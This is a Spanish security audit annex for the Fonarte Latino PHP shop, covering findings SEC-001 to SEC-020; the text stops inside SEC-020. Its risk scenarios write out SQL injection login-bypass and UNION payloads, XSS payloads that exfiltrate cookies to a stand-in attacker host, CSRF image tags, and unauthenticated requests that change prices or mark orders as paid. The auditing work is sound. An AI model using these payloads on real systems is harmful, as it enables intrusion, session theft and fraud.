# Anexo 1 — Registro detallado de hallazgos de seguridad
## Proyecto Fonarte Latino · complemento de `IMPLEMENTATION_PLAN_PHP8_SEGURIDAD_FONARTE.md`

> **Clasificación:** documento interno. No debe desplegarse en el árbol servido por la aplicación.
> **Ningún secreto se reproduce**: todos los valores sensibles aparecen como `[REDACTADO]`.
> **Naturaleza:** análisis estático. No se ejecutaron ataques, no se consultó la base de datos y no
> se envió ninguna petición al sitio en producción.

**Totales: 29 hallazgos — 26 confirmados · 3 probables · 0 pendientes de verificación.**
Severidad: **11 críticos · 8 altos · 10 medios · 3 bajos.**

| Estado | IDs |
|---|---|
| Confirmado (26) | SEC-001 a SEC-020, SEC-023 a SEC-028 |
| Probable (3) | SEC-021, SEC-022, SEC-029 |
| Pendiente (0) | — |

---

## SEC-001 — Credenciales de infraestructura en archivo de texto versionado y público

| Campo | Contenido |
|---|---|
| **Categoría** | Exposición de secretos |
| **Archivo y líneas** | `pass .txt` (raíz del proyecto, 1 628 bytes); rastreado por Git; 5 commits en su historial (`73efe18`, `c36142c`, `951a4e5`, `b07a720`, `5858030`); remoto `https://github.com/FonarteLatino/www.fonartelatino.com.git` |
| **Evidencia** | El archivo contiene credenciales del panel de hosting, de un servidor SQL en Azure, de cuentas de correo, de una cuenta de GitHub y códigos de respaldo de doble factor, además de enlaces a informes. Valores = `[REDACTADO]`. El `.gitignore` incluye el patrón `pass*.txt`, pero **el archivo ya estaba rastreado** y la directiva no afecta a archivos ya versionados. El repositorio responde **HTTP 200 sin autenticación**. |
| **Estado** | Confirmado |
| **Severidad** | Crítica (CVSS cualitativo: compromiso total de infraestructura) |
| **Impacto** | Acceso al hosting, a la base de datos de producción, a las cuentas de correo corporativo, a la organización de GitHub y a los mecanismos de segundo factor. |
| **Escenario de riesgo** | Cualquier persona con la URL del repositorio descarga el archivo y obtiene acceso directo a la infraestructura, sin interactuar con el sitio ni explotar ninguna vulnerabilidad de la aplicación. La rotación de credenciales no elimina el acceso al historial hasta que se reescriba. |
| **Recomendación** | Rotar todas las credenciales y regenerar los códigos de doble factor; privatizar el repositorio; purgar el historial (`git filter-repo`/BFG); eliminar el archivo del árbol; almacenar los secretos en un gestor. |
| **Archivos a modificar** | `pass .txt` (eliminar); `.gitignore`; `.git` (historial); configuración del repositorio en GitHub |
| **Prueba de corrección** | `git log --all -- "pass .txt"` sin resultados tras la purga · `curl` a la URL pública → 404 · las credenciales antiguas no autentican en ningún servicio |
| **Riesgo de regresión** | Nulo en la aplicación; **alto en el proceso**: los clones existentes quedan inválidos y es necesario re-clonar y reconfigurar accesos |
| **Tarea** | T-001 |

## SEC-002 — Credenciales de base de datos de producción y prueba en el repositorio

| Campo | Contenido |
|---|---|
| **Categoría** | Exposición de secretos |
| **Archivo y líneas** | `Connections/conexion.php:20-26` (bloque «SERVIDOR DE PRUBA») y `:29-39` (bloque «SERVIDOR DE PRODUCCION») |
| **Evidencia** | Ambos bloques, comentados, contienen host, nombre de base, usuario y contraseña en claro (`$password_conexion = "[REDACTADO]"`). El archivo está rastreado por Git y se sirve en `/Connections/conexion.php`. |
| **Estado** | Confirmado |
| **Severidad** | Crítica |
| **Impacto** | Acceso directo y completo a `fonartecommerce`: datos personales de clientes, pedidos, direcciones y administradores, sin pasar por la aplicación. |
| **Escenario de riesgo** | Con las credenciales del bloque de producción y el host indicado, un atacante se conecta desde Internet con cualquier cliente MySQL y descarga o altera la base. |
| **Recomendación** | Rotar la contraseña del usuario de BD; eliminar los bloques comentados; mover la configuración a variables de entorno fuera del *document root*; aplicar privilegios mínimos (`SELECT, INSERT, UPDATE, DELETE` sobre el esquema, sin `DROP`/`ALTER`/`FILE`); denegar HTTP a `Connections/`. |
| **Archivos a modificar** | `Connections/conexion.php`; nuevo `lib/config.php`; `.htaccess`; panel de BD (privilegios) |
| **Prueba de corrección** | El repositorio no contiene cadenas de contraseña · el usuario antiguo no puede conectar · `curl /Connections/conexion.php` → 403 |
| **Riesgo de regresión** | Medio: un error en la carga de configuración impide el arranque (mitigar con *fail fast* controlado y verificación en staging) |
| **Tarea** | T-001, T-026 |

## SEC-003 — Contraseña de la cuenta de correo en texto plano

| Campo | Contenido |
|---|---|
| **Categoría** | Exposición de secretos |
| **Archivo y líneas** | `configuraciones_email.php:23` (`$psw_de = "[REDACTADO]"`); consumido por los 9 archivos `mail_*.php` |
| **Evidencia** | El archivo está rastreado por Git y se sirve por HTTP. Contiene además correos personales del equipo (dato personal innecesario en el código). |
| **Estado** | Confirmado |
| **Severidad** | Crítica |
| **Impacto** | Suplantación de correo corporativo, *phishing* a clientes, restablecimiento de contraseñas de otros servicios que usen ese buzón y daño reputacional del dominio. |
| **Escenario de riesgo** | Un atacante accede al buzón, lee respuestas de clientes, envía correos en nombre de la marca y utiliza el correo para restablecer credenciales de servicios asociados. |
| **Recomendación** | Rotar la contraseña; mover a variable de entorno; restringir la cuenta a envío SMTP; configurar SPF, DKIM y DMARC; revisar el historial de envíos; retirar los correos personales del código. |
| **Archivos a modificar** | `configuraciones_email.php`; los 14 archivos que envían correo; `lib/config.php`; DNS del dominio |
| **Prueba de corrección** | El archivo no contiene contraseñas · los correos transaccionales se envían con la nueva credencial · DMARC en modo monitor |
| **Riesgo de regresión** | Medio: si la rotación se hace sin actualizar la configuración, se cae el envío de correo (decisión D-09: periodo de coexistencia) |
| **Tarea** | T-001, T-026 |

## SEC-004 — Claves secretas de reCAPTCHA en el código

| Campo | Contenido |
|---|---|
| **Categoría** | Exposición de secretos |
| **Archivo y líneas** | `procesa.php:6`; `registrate_procesa.php:46`; tercer secreto en el comentario de `registrate_procesa.php:45` |
| **Evidencia** | Tres claves secretas en claro, versionadas, en un repositorio público (`$secret = "[REDACTADO]"`). |
| **Estado** | Confirmado |
| **Severidad** | Alta |
| **Impacto** | Anulación de la única protección antispam del sitio: alta masiva de cuentas y de registros en `contacto`. |
| **Escenario de riesgo** | Con el secreto, un atacante resuelve captchas por un servicio de terceros y automatiza el registro de usuarios y el envío de comentarios; también puede agotar la cuota de la cuenta. |
| **Recomendación** | Regenerar el par de claves en la consola de reCAPTCHA; mover el secreto a configuración; validar `hostname` y `action` en la respuesta de Google; añadir *rate limiting* por IP. |
| **Archivos a modificar** | `procesa.php`; `registrate_procesa.php`; `lib/config.php`; consola de reCAPTCHA |
| **Prueba de corrección** | Un token obtenido desde otro dominio es rechazado · el alta automatizada sin captcha válido falla |
| **Riesgo de regresión** | Bajo: el flujo del formulario no cambia |
| **Tarea** | T-001, T-026 |

## SEC-005 — Dump de la base de datos con datos personales descargable por HTTP

| Campo | Contenido |
|---|---|
| **Categoría** | Exposición de datos |
| **Archivo y líneas** | `script_BD/fonartecommerce.sql` (2.27 MB); `script_BD/index.php` (solo `header("Location: ../index.php")`, que no protege el `.sql`) |
| **Evidencia** | El dump contiene `usuarios` (5 filas con `usr` y `psw` en **texto plano**), `usuarios_ecommerce`, `direcciones`, `pedido` y `contacto`. Está rastreado por Git y se sirve por HTTP. |
| **Estado** | Confirmado |
| **Severidad** | Crítica |
| **Impacto** | Exfiltración de datos personales de clientes (nombre, correo, teléfono, dirección) y de credenciales administrativas; incidente de protección de datos con posibles obligaciones legales de notificación (decisión D-08). |
| **Escenario de riesgo** | Descarga directa del archivo con una sola petición `GET`; no requiere ninguna credencial ni conocimiento técnico. |
| **Recomendación** | **Primero** generar un respaldo privado verificado (T-003); **después** retirar el dump del *webroot*, purgar el historial y bloquear `script_BD/` y las extensiones `.sql`. |
| **Archivos a modificar** | `script_BD/fonartecommerce.sql` (mover); `script_BD/index.php`; `.htaccess`; historial de Git |
| **Prueba de corrección** | `curl https://<sitio>/script_BD/fonartecommerce.sql` → 403/404 · el respaldo privado existe y su restauración está probada |
| **Riesgo de regresión** | Nulo en la aplicación; **crítico** si se retira antes de crear el respaldo |
| **Tarea** | T-003, T-004 |

## SEC-006 — Inyección SQL en el inicio de sesión administrativo (bypass de autenticación)

| Campo | Contenido |
|---|---|
| **Categoría** | Inyección SQL |
| **Archivo y líneas** | `login.php:57` (consulta); origen de datos `:49-50`; evaluación `:60`; efecto `:69` |
| **Evidencia** | `$LoginRS__query="SELECT * FROM usuarios WHERE usr='".$loginUsername."' AND psw='".$password."'";` — concatenación directa de `$_POST['usr']` y `$_POST['psw']`, sin escapado ni preparadas. La función `GetSQLValueString` está definida en el mismo archivo (`:15`) con la línea de escapado **comentada** y ni siquiera se usa aquí. |
| **Estado** | Confirmado |
| **Severidad** | Crítica |
| **Impacto** | Control administrativo total: catálogo, precios, cupones, pedidos y datos de clientes. Escalada desde Internet sin credenciales. |
| **Escenario de riesgo** | `POST /login.php` con `usr=admin' OR '1'='1' -- &psw=x` construye `SELECT * FROM usuarios WHERE usr='admin' OR '1'='1' -- ' AND psw='x'`, que devuelve la primera fila de `usuarios`; `mysqli_num_rows()` ≠ 0 y se establece `$_SESSION['MM_Username_Panel']`. |
| **Recomendación** | Sentencia preparada con `bind_param`; comparación con `password_verify` (ver SEC-008); regeneración de sesión (SEC-021); límite de intentos; segundo factor. |
| **Archivos a modificar** | `login.php`; nuevo `lib/db.php`; nuevo `lib/auth.php` |
| **Prueba de corrección** | Las cargas `' OR '1'='1`, `admin'--`, `' UNION SELECT …` devuelven error de credenciales · revisión de registros en busca de intentos previos |
| **Riesgo de regresión** | Medio: el flujo de redirección actual usa `<script>window.location`; la preparada no debe alterar ese comportamiento |
| **Tarea** | T-007 (parche urgente), T-029 (capa definitiva) |

## SEC-007 — Inyección SQL en el inicio de sesión de clientes

| Campo | Contenido |
|---|---|
| **Categoría** | Inyección SQL |
| **Archivo y líneas** | `cuenta.php:67` (consulta con `GetSQLValueString`), `:60` (origen), `:84` (efecto en sesión) |
| **Evidencia** | `sprintf("SELECT * FROM usuarios_ecommerce WHERE email=%s AND psw=%s", GetSQLValueString($_POST['email'],"text"), GetSQLValueString($_POST['psw'],"text"))`. La función en el caso `"text"` solo agrega comillas: `"'" . $theValue . "'"`, sin escapar. |
| **Estado** | Confirmado |
| **Severidad** | Crítica |
| **Impacto** | Acceso a cuentas ajenas, con sus pedidos y direcciones; base para modificar pedidos de terceros. |
| **Escenario de riesgo** | `email=a' OR '1'='1` en el formulario de acceso autentica como el primer cliente de la tabla. La función de escapado se *invoca*, lo que da una falsa apariencia de seguridad y explica la persistencia del defecto. |
| **Recomendación** | Idéntica a SEC-006, aplicada también a `registrate_procesa.php:68-69`. |
| **Archivos a modificar** | `cuenta.php`; `registrate_procesa.php`; `lib/db.php` |
| **Prueba de corrección** | Cargas de inyección rechazadas · prueba unitaria de la capa de datos con comillas simples y dobles |
| **Riesgo de regresión** | Medio (mismo flujo de redirección) |
| **Tarea** | T-007, T-029 |

## SEC-008 — Contraseñas almacenadas en texto plano

| Campo | Contenido |
|---|---|
| **Categoría** | Autenticación / gestión de credenciales |
| **Archivo y líneas** | Esquema: `usuarios.psw text`, `usuarios_ecommerce.psw text`; inserción `registrate_procesa.php:64-71`; comparación `login.php:57`, `cuenta.php:67`; copia en sesión `cuenta.php:84` |
| **Evidencia** | El dump contiene 5 filas de `usuarios` cuyos valores de `psw` tienen 5-8 caracteres y **ninguna firma de hash** (ni bcrypt `$2y$`, ni 32/40/64 hex). En el código: **0 usos** de `password_hash`, `password_verify` o `crypt`. |
| **Estado** | Confirmado |
| **Severidad** | Crítica |
| **Impacto** | Cualquier lectura de la tabla (por SEC-002, SEC-005, SEC-012 o acceso directo) entrega contraseñas utilizables de inmediato; reutilización de credenciales en otros servicios. |
| **Escenario de riesgo** | Un atacante que obtiene el dump (SEC-005) inicia sesión en el panel sin ningún trabajo de ruptura, y prueba las mismas contraseñas en los correos corporativos. |
| **Recomendación** | Migrar a `password_hash(PASSWORD_DEFAULT)`; rehash progresivo con `password_needs_rehash` en cada inicio de sesión; forzar el cambio a las cuentas administrativas; no guardar la contraseña en sesión (SEC-027). |
| **Archivos a modificar** | `login.php`, `cuenta.php`, `registrate_procesa.php`; pantalla de cambio de contraseña (nueva); tabla `usuarios`/`usuarios_ecommerce` |
| **Prueba de corrección** | La columna `psw` contiene cadenas con prefijo de hash · inicio de sesión funcional con las contraseñas migradas · 0 contraseñas recuperables |
| **Riesgo de regresión** | **Alto**: la operación es irreversible y afecta a todas las cuentas (decisión D-04) |
| **Tarea** | T-028 |

## SEC-009 — Endpoints AJAX administrativos sin autenticación

| Campo | Contenido |
|---|---|
| **Categoría** | Autorización |
| **Archivo y líneas** | `ajax_contenido_borra_prod.php` (UPDATE `:41-49`) · `ajax_contenido_borra_prod_otro.php` (UPDATE `:65-72`) · `ajax_contenido_borra_dir.php` (DELETE `:46-52`) · `ajax_contenido_categoria.php` (UPDATE `:39-45`) · `ajax_contenido_genero.php` (UPDATE `:39-45`) · `ajax_contenido_precio.php` (UPDATE `:39-45`) · `ajax_contenido_precio_envio.php` (UPDATE `:39-46`) · `ajax_contenido_edita_cupon.php` (consulta de cupones) · `ajax_contenido_ticket.php` (UPDATE `:149-172`) |
| **Evidencia** | Ninguno incluye `session_start()` ni la comprobación `MM_Username_Panel`. Se verificó la ausencia de `auto_prepend_file`, de `.htaccess` en el directorio y de guarda en archivo incluido. Contraste: las páginas que abren los modales **sí** tienen la guarda (`admin_productos.php:39`, `admin_generos.php:39`, …). |
| **Estado** | Confirmado |
| **Severidad** | Crítica |
| **Impacto** | Cualquier visitante anónimo puede despublicar productos, borrar direcciones, cambiar precios, renombrar categorías y géneros y alterar tarifas de envío. |
| **Escenario de riesgo** | `POST` a `ajax_contenido_precio.php` con `MM_update=form1&id_precio=1&precio=1` cambia el precio del nivel 1 sin sesión. `POST` a `ajax_contenido_borra_prod.php` despublica el producto indicado. |
| **Recomendación** | Guarda común (`require_admin()`) al inicio de todos los endpoints; exigir `POST` para escrituras; token CSRF; respuesta JSON con código de estado. |
| **Archivos a modificar** | Los 11 endpoints funcionales; nuevo `lib/auth.php`; formularios que los invocan |
| **Prueba de corrección** | Petición anónima (GET y POST) a cada endpoint → 401/403 y **0 cambios en la base** |
| **Riesgo de regresión** | **Alto operativo**: una guarda incorrecta deja el panel inoperante |
| **Tarea** | T-009, T-032 |

## SEC-010 — Aprobación de pedidos y envío de correo sin autenticación

| Campo | Contenido |
|---|---|
| **Categoría** | Autorización / lógica de negocio |
| **Archivo y líneas** | `ajax_contenido_ticket.php:149-172`; enlace generado en `:323` |
| **Evidencia** | `if(isset($_GET['pagado']) and ($_GET['pagado']==1)) { UPDATE pedido SET estatus=3, descripcion_estatus='PAGADO' …; $correo_comprador=$_GET['email']; include_once("mail_confirmacion_pago.php"); }`. Sin sesión, sin CSRF, sin comprobación de propiedad y con el destinatario del correo controlado por la URL. |
| **Estado** | Confirmado |
| **Severidad** | Crítica |
| **Impacto** | Falsificación de registros financieros (pedidos «pagados» sin pago), envío de correo no solicitado desde el dominio y pérdida de trazabilidad contable. |
| **Escenario de riesgo** | `GET /ajax_contenido_ticket.php?id_pedido=1&pagado=1&email=atacante@example.com` marca el pedido 1 como pagado y envía la confirmación a la dirección indicada. |
| **Recomendación** | Convertir en `POST` autenticado con CSRF y verificación de rol; derivar el destinatario de `usuarios_ecommerce.email`; registrar quién cambió el estado y cuándo. |
| **Archivos a modificar** | `ajax_contenido_ticket.php`; `mail_confirmacion_pago*.php`; `bienvenida.php` (emisión del botón) |
| **Prueba de corrección** | `GET` anónimo con `pagado=1` → 403 y pedido sin cambios · el correo va siempre al titular |
| **Riesgo de regresión** | Medio: cambia la interacción del botón (decisión D-10) |
| **Tarea** | T-009, T-032 |

## SEC-011 — Acceso a pedidos ajenos (IDOR)

| Campo | Contenido |
|---|---|
| **Categoría** | Autorización / control de propiedad |
| **Archivo y líneas** | `ajax_contenido_ticket.php:67`, `:100`, `:112`, `:119`; `estampa.php:54`, `:129` |
| **Evidencia** | Todas las consultas filtran solo por `pedido.id = $_GET['id_pedido']`; en ningún punto se compara con `$_SESSION['USUARIO_ECOMMERCE']['id']`. El endpoint no exige sesión. `js/ticket_handler.js` mantiene además una caché por identificador. |
| **Estado** | Confirmado |
| **Severidad** | Alta |
| **Impacto** | Exfiltración masiva de datos personales: nombre, correo, teléfono, dirección completa, productos y total de cada pedido. |
| **Escenario de riesgo** | Recorrer `id_pedido=1..N` devuelve el ticket completo de cada pedido; el identificador es un entero secuencial y la respuesta es HTML con todos los datos. |
| **Recomendación** | Exigir sesión y comprobar la propiedad (`WHERE id=? AND id_usuario=?`) o el rol administrativo; considerar identificadores no secuenciales; registrar accesos anómalos. |
| **Archivos a modificar** | `ajax_contenido_ticket.php`; `estampa.php`; `lib/auth.php` |
| **Prueba de corrección** | Dos sesiones de cliente distintas no pueden leer los pedidos de la otra · un cliente no accede al ticket ajeno |
| **Riesgo de regresión** | Bajo |
| **Tarea** | T-009 |

## SEC-012 — Inyección SQL por concatenación en la capa pública

| Campo | Contenido |
|---|---|
| **Categoría** | Inyección SQL |
| **Archivo y líneas** | ~45 sitios. Públicos: `catalogo.php:46,88,103,145,212`; `generos.php:38,47`; `firelink.php:46,74,83,97,124`; `js_despliega_art.php:88,126,147,166,187,219`; `js_estados.php:35`; `ajax_contenido_borra_prod.php:94`; `ajax_contenido_ticket.php:67,100`; `ajax_contenido_borra_dir.php:41`; `ajax_contenido_categoria.php:64`; `ajax_contenido_genero.php:64`; `ajax_contenido_precio.php:65`; `ajax_contenido_precio_envio.php:66`; `ajax_contenido_borra_prod_otro.php:59`; `ajax_contenido_selecciona_dir.php:50`; `reporte_excel.php:53,60,67`. Autenticados: `admin_ver_producto.php:162`; `admin_edita_cupon.php:90`; `ajax_contenido_edita_cupon.php:7`; `estampa.php:54,129`; `pago.php:115,128,213`; `form_nueva_direccion.php:43,50` |
| **Evidencia** | Concatenación directa de `$_GET`/`$_POST` en cadenas SQL, sin entrecomillado ni conversión. Ejemplo: `$query_ProductosPagination = "SELECT * FROM productos where categoria=".$_GET['categoria']." and prendido=1";` (`catalogo.php:103`). |
| **Estado** | Confirmado |
| **Severidad** | Crítica |
| **Impacto** | Lectura y modificación de toda la base de datos; extracción de contraseñas en claro (SEC-008); escalada a control administrativo. |
| **Escenario de riesgo** | `catalogo.php?categoria=0 UNION SELECT usr, psw, … FROM usuarios` devuelve columnas de `usuarios` en el propio HTML. La inyección ciega no es necesaria: los errores del motor se muestran (SEC-024). Los endpoints sin autenticación permiten lo mismo sin sesión. |
| **Recomendación** | Sentencias preparadas en el 100 % de las consultas; validación de tipo con `filter_input`; eliminación de `GetSQLValueString`; desactivar la visualización de errores. |
| **Archivos a modificar** | Los ~45 archivos listados + `lib/db.php` |
| **Prueba de corrección** | Batería de cargas (`'`, `"`, `--`, `UNION SELECT`, `OR 1=1`, `%`, `_`) en cada parámetro inventariado: sin error de motor, sin datos extra, sin cambio de comportamiento |
| **Riesgo de regresión** | **Alto** por volumen; mitigado con trabajo por lotes y regresión funcional completa |
| **Tarea** | T-029 |

## SEC-013 — Exportación completa de pedidos sin autenticación

| Campo | Contenido |
|---|---|
| **Categoría** | Autorización / exposición de datos |
| **Archivo y líneas** | `reporte_excel.php:1-4` (cabeceras), `:53`, `:60`, `:67` (consultas); sin `session_start` ni comprobación |
| **Evidencia** | Emite `Content-Type: application/vnd.ms-excel` y `content-disposition: attachment;filename=Reporte_Fonarte.xls`, con `SELECT * FROM pedido` en un rango de fechas aportado por `$_POST`. |
| **Estado** | Confirmado |
| **Severidad** | Alta |
| **Impacto** | Descarga completa del histórico de pedidos sin autenticación (importes, usuarios, cupones). |
| **Escenario de riesgo** | `POST` anónimo con `tipo=1&fecha_inicio=2000-01-01&fecha_final=2030-01-01` devuelve todos los pedidos; una comilla en `fecha_inicio` permite inyectar. |
| **Recomendación** | Exigir sesión administrativa; validar fechas con `DateTime`; aplicar `LIMIT`; registrar auditoría de exportaciones. |
| **Archivos a modificar** | `reporte_excel.php`; `lib/auth.php` |
| **Prueba de corrección** | `POST` anónimo → 401/403 · fechas inválidas rechazadas · la exportación aparece en el registro de auditoría |
| **Riesgo de regresión** | Bajo |
| **Tarea** | T-009 |

## SEC-014 — XSS reflejado

| Campo | Contenido |
|---|---|
| **Categoría** | Cross-Site Scripting |
| **Archivo y líneas** | `ajax_contenido_borra_prod.php:109` y `:135`; `busqueda.php:126`; `ajax_contenido_borra_dir.php:93`; `ajax_contenido_borra_prod_otro.php:114`; `ajax_contenido_selecciona_dir.php:311`; `ajax_contenido_ticket.php:181`, `:311`, `:323` |
| **Evidencia** | Parámetros de URL impresos sin `htmlspecialchars`, en texto (`<h4>`) y en atributos (`value`, `action`, `href`) y en `<title>`. Ejemplo: `<h4 …>&#191;Seguro deseas eliminar el producto #<?php echo $_GET['id_producto']; ?>?</h4>`. |
| **Estado** | Confirmado |
| **Severidad** | Alta |
| **Impacto** | Ejecución de script en el origen del sitio: robo de cookie de sesión (agravado por SEC-021), redirección a *phishing*, acciones en nombre del usuario. |
| **Escenario de riesgo** | `ajax_contenido_borra_prod.php?id_producto="><script>fetch('https://atacante/?c='+document.cookie)</script>` ejecuta el script al abrir el modal. En `busqueda.php`, `?artista=</title><script>…` cierra el título y ejecuta. |
| **Recomendación** | Escape contextual en la emisión (`e()` para HTML, `e_attr()` para atributos); convertir identificadores a entero antes de imprimir; CSP en modo `Report-Only`. |
| **Archivos a modificar** | Los 8 archivos listados; nuevo `lib/view.php` |
| **Prueba de corrección** | Los payloads se renderizan como texto · escaneo automatizado sin hallazgos en esos parámetros |
| **Riesgo de regresión** | Bajo |
| **Tarea** | T-030 |

## SEC-015 — XSS almacenado de cliente hacia administrador

| Campo | Contenido |
|---|---|
| **Categoría** | Cross-Site Scripting |
| **Archivo y líneas** | Entrada: `registrate_procesa.php:65-68`. Salida: `ajax_contenido_ticket.php:270` (`nombre`, `apepat`, `apemat`), `:271` (`email`), `:279-285` (`nombre_recibe`, `tel_recibe`, `calle`, `colonia`, `muni_dele`, `cp`, `entre_calle_1/2`). Render en cliente: `js/ticket_handler.js:74` (`innerHTML`) |
| **Evidencia** | Los valores se insertan en la base tal cual y se imprimen sin escapar; el administrador los ve al abrir el ticket desde `bienvenida.php:234`, donde el HTML se inyecta con `innerHTML`. |
| **Estado** | Confirmado |
| **Severidad** | Alta |
| **Impacto** | Secuestro de la sesión administrativa y ejecución de acciones privilegiadas en nombre del administrador; el dato queda almacenado (persistente). |
| **Escenario de riesgo** | Un visitante se registra con nombre `<img src=x onerror=fetch('https://atacante/?c='+document.cookie)>`, hace un pedido y, cuando el administrador abre el ticket, la cookie se exfiltra (no es `HttpOnly`, SEC-021). |
| **Recomendación** | Escapar en `ajax_contenido_ticket.php`; sustituir `innerHTML` por construcción de DOM con `textContent`; añadir `HttpOnly`; validar el formato del nombre en el alta. |
| **Archivos a modificar** | `ajax_contenido_ticket.php`; `registrate_procesa.php`; `js/ticket_handler.js`; `lib/view.php` |
| **Prueba de corrección** | Registrar un usuario con `<img src=x onerror=alert(1)>` y abrir su ticket: se muestra el texto literal |
| **Riesgo de regresión** | Bajo |
| **Tarea** | T-030 |

## SEC-016 — XSS almacenado en fichas y listados públicos

| Campo | Contenido |
|---|---|
| **Categoría** | Cross-Site Scripting |
| **Archivo y líneas** | 204 emisiones; ejemplos: `producto_detalle.php:247` (`<title>`), `index.php:347,397,451,500` (`artista`, `album`), `index.php:465`, `admin_ver_producto.php` (30), `admin_cupon.php` (6), `pedido_resto_mundo.php` (10), `mi_perfil.php:152` |
| **Evidencia** | `echo $row_*[...]` sin escapar en todo el sistema; 24 usos de `htmlspecialchars` frente a 204 emisiones. |
| **Estado** | Confirmado |
| **Severidad** | Media |
| **Impacto** | Persistencia de código en páginas públicas, desfiguración y redirección de visitantes. |
| **Escenario de riesgo** | Un administrador (o alguien con acceso al panel, hoy alcanzable por SEC-006) guarda `"><script>` en `artista`; el código se ejecuta en la ficha y en el inicio para todos los visitantes. Los campos `promo`/`descripcion` admiten HTML por diseño y amplifican el riesgo. |
| **Recomendación** | Escape sistemático en la emisión; para el HTML permitido, sanear al guardar con lista blanca (HTML Purifier) y renderizar con `raw()` explícita. |
| **Archivos a modificar** | `index.php`, `producto_detalle.php`, `admin_ver_producto.php`, `mi_perfil.php` y los demás archivos con emisiones; `lib/view.php` |
| **Prueba de corrección** | Guardar un producto con `"><script>` en `artista` y comprobar que se muestra como texto |
| **Riesgo de regresión** | Bajo (riesgo de doble escape, mitigado con inventario previo) |
| **Tarea** | T-030 |

## SEC-017 — Manipulación del precio del carrito desde la URL

| Campo | Contenido |
|---|---|
| **Categoría** | Lógica de negocio / integridad |
| **Archivo y líneas** | `producto_detalle.php:194-222` (alta), `:212` (`GetSQLValueString($_GET['precio'], "int")`); propagación: `ajax_contenido_selecciona_dir.php:265-266` (precio), `:273` (subtotal), `:285` (total), `:288-294` (UPDATE del pedido); variante: `producto_detalle_otro.php:172-178`; cantidad: `carrito.php:57` |
| **Evidencia** | El precio se toma de la URL, no de la tabla `precios`. `id_producto_fonarte`, `artista` y `album` también proceden de `$_GET`. No hay verificación contra `productos.clave_precio` → `precios.precio`. |
| **Estado** | Confirmado |
| **Severidad** | Crítica |
| **Impacto** | Fraude económico directo: compra de cualquier disco a un peso (o a un importe negativo), con pedido válido y correo de confirmación real. |
| **Escenario de riesgo** | `GET /producto_detalle/5/x?add_carrito=1&id_producto=5&precio=1` inserta la línea con precio 1; el total del pedido se calcula desde ese valor y el pago se solicita por el importe manipulado. |
| **Recomendación** | Eliminar `precio`, `artista`, `album` e `id_producto_fonarte` de la URL; leerlos en el servidor; validar `cantidad` (1..99); recalcular el total siempre en servidor; registrar el precio unitario aplicado. |
| **Archivos a modificar** | `producto_detalle.php`, `producto_detalle_otro.php`, `carrito.php`, `ajax_contenido_selecciona_dir.php`, `pago.php`; emisores de los enlaces (`firelinkPlantilla.php`, `katylaoruga.php`) |
| **Prueba de corrección** | El precio manipulado se ignora y se aplica el de catálogo · `cantidad` inválida rechazada · el total del pedido = suma de precios de catálogo × cantidad + envío − cupón |
| **Riesgo de regresión** | **Medio-alto**: es el flujo de compra; mantener el parámetro aceptado pero ignorado para no romper enlaces antiguos |
| **Tarea** | T-008 |

## SEC-018 — Ausencia de CSRF y operaciones de estado por GET

| Campo | Contenido |
|---|---|
| **Categoría** | CSRF |
| **Archivo y líneas** | Todos los formularios; acciones destructivas por GET: `d_semana.php:60-70`, `lanzamientos.php:70-80`, `novedades.php:63-72`, `en_detalle.php:62-71`; `ajax_contenido_ticket.php:149`; alta de carrito `producto_detalle.php:194`; escrituras POST sin token: `ajax_contenido_borra_prod.php:41`, `admin_nuevo_producto.php:117` y siguientes |
| **Evidencia** | **0 tokens CSRF** en todo el árbol (búsqueda de `csrf`, `token`, `nonce`, `hash_equals`). Los formularios solo envían un campo `MM_update`/`MM_insert`/`inserta` con valor fijo y conocido. |
| **Estado** | Confirmado |
| **Severidad** | Alta |
| **Impacto** | Un administrador que visite una página maliciosa puede borrar secciones del catálogo o aprobar pedidos sin saberlo; un cliente puede recibir productos no solicitados en el carrito. |
| **Escenario de riesgo** | `<img src="https://sitio/d_semana.php?borra=1&id_producto=12">` en cualquier página visitada por el administrador elimina el disco de la semana. `<img src="https://sitio/ajax_contenido_ticket.php?id_pedido=7&pagado=1&email=x">` marca un pedido como pagado. |
| **Recomendación** | Token por sesión (`random_bytes`) validado con `hash_equals`; operaciones de estado solo por `POST`; `SameSite=Lax`; comprobación de `Origin`/`Referer`. |
| **Archivos a modificar** | Las 19 páginas administrativas, `carrito.php`, `pago.php`, los 11 endpoints, las 4 páginas con borrado por GET; `lib/auth.php` |
| **Prueba de corrección** | `POST` sin token → 403 · `GET` a acción de escritura → 405 · las operaciones legítimas siguen funcionando |
| **Riesgo de regresión** | Medio (un token mal emitido bloquea el panel) |
| **Tarea** | T-032 |

## SEC-019 — Función de escapado SQL neutralizada (causa raíz)

| Campo | Contenido |
|---|---|
| **Categoría** | Inyección SQL (causa raíz) |
| **Archivo y líneas** | 60 archivos; ejemplo canónico `index.php:3-32` con la línea de escape comentada en `:10`; también `login.php:15`, `catalogo.php:15`, `pago.php:24`, `ajax_contenido_ticket.php:10` |
| **Evidencia** | `#$theValue = function_exists("mysql_real_escape_string") ? …` comentada con `#`; el caso `"text"` se limita a `"'" . $theValue . "'"`, sin escapar. |
| **Estado** | Confirmado |
| **Severidad** | Alta |
| **Impacto** | Es la causa raíz de SEC-006, SEC-007 y SEC-012; cualquier parche que no la elimine deja el sistema inyectable. |
| **Escenario de riesgo** | Un desarrollador ve `GetSQLValueString(..., "text")` y asume que el valor está saneado; introduce una consulta nueva con esa función y crea una inyección nueva. |
| **Recomendación** | Eliminar la función y toda dependencia; prohibir su reaparición mediante revisión de código; documentar la regla. |
| **Archivos a modificar** | Los 66 archivos con la definición; `lib/db.php` |
| **Prueba de corrección** | `grep -c "function GetSQLValueString"` = 0 · todas las consultas usan `bind_param` |
| **Riesgo de regresión** | Medio (transversal) |
| **Tarea** | T-029 |

## SEC-020 — Carga de archivos sin autenticación ni validación de contenido

| Campo | Contenido |
|---|---|
| **Categoría** | Gestión de archivos |
| **Archivo y líneas** | `sube_foto_portada.php:1-48` (`:10-13` lista blanca, `:24` nombre, `:37` `move_uploaded_file`); `sube_foto_secundaria.php`; `sube_foto_portada_play.php`; `sube_foto_secundaria_play.php` |
| **Evidencia** | Sin `session_start()` ni comprobación de sesión; validación solo por extensión; nombre original concatenado en la ruta; sin `finfo`, sin límite de tamaño propio, sin procesamiento de imagen. |
| **Estado** | Confirmado |
| **Severidad** | Alta |
| **Impacto** | Escritura anónima en el *webroot* (desfiguración, agotamiento de disco de 663 MB ya usados) y posible *path traversal* en el nombre. **La lista blanca de extensiones impide guardar `.php`**, lo que descarta la ejecución remota directa: debe reconocerse como mitigación existente y conservarse. |
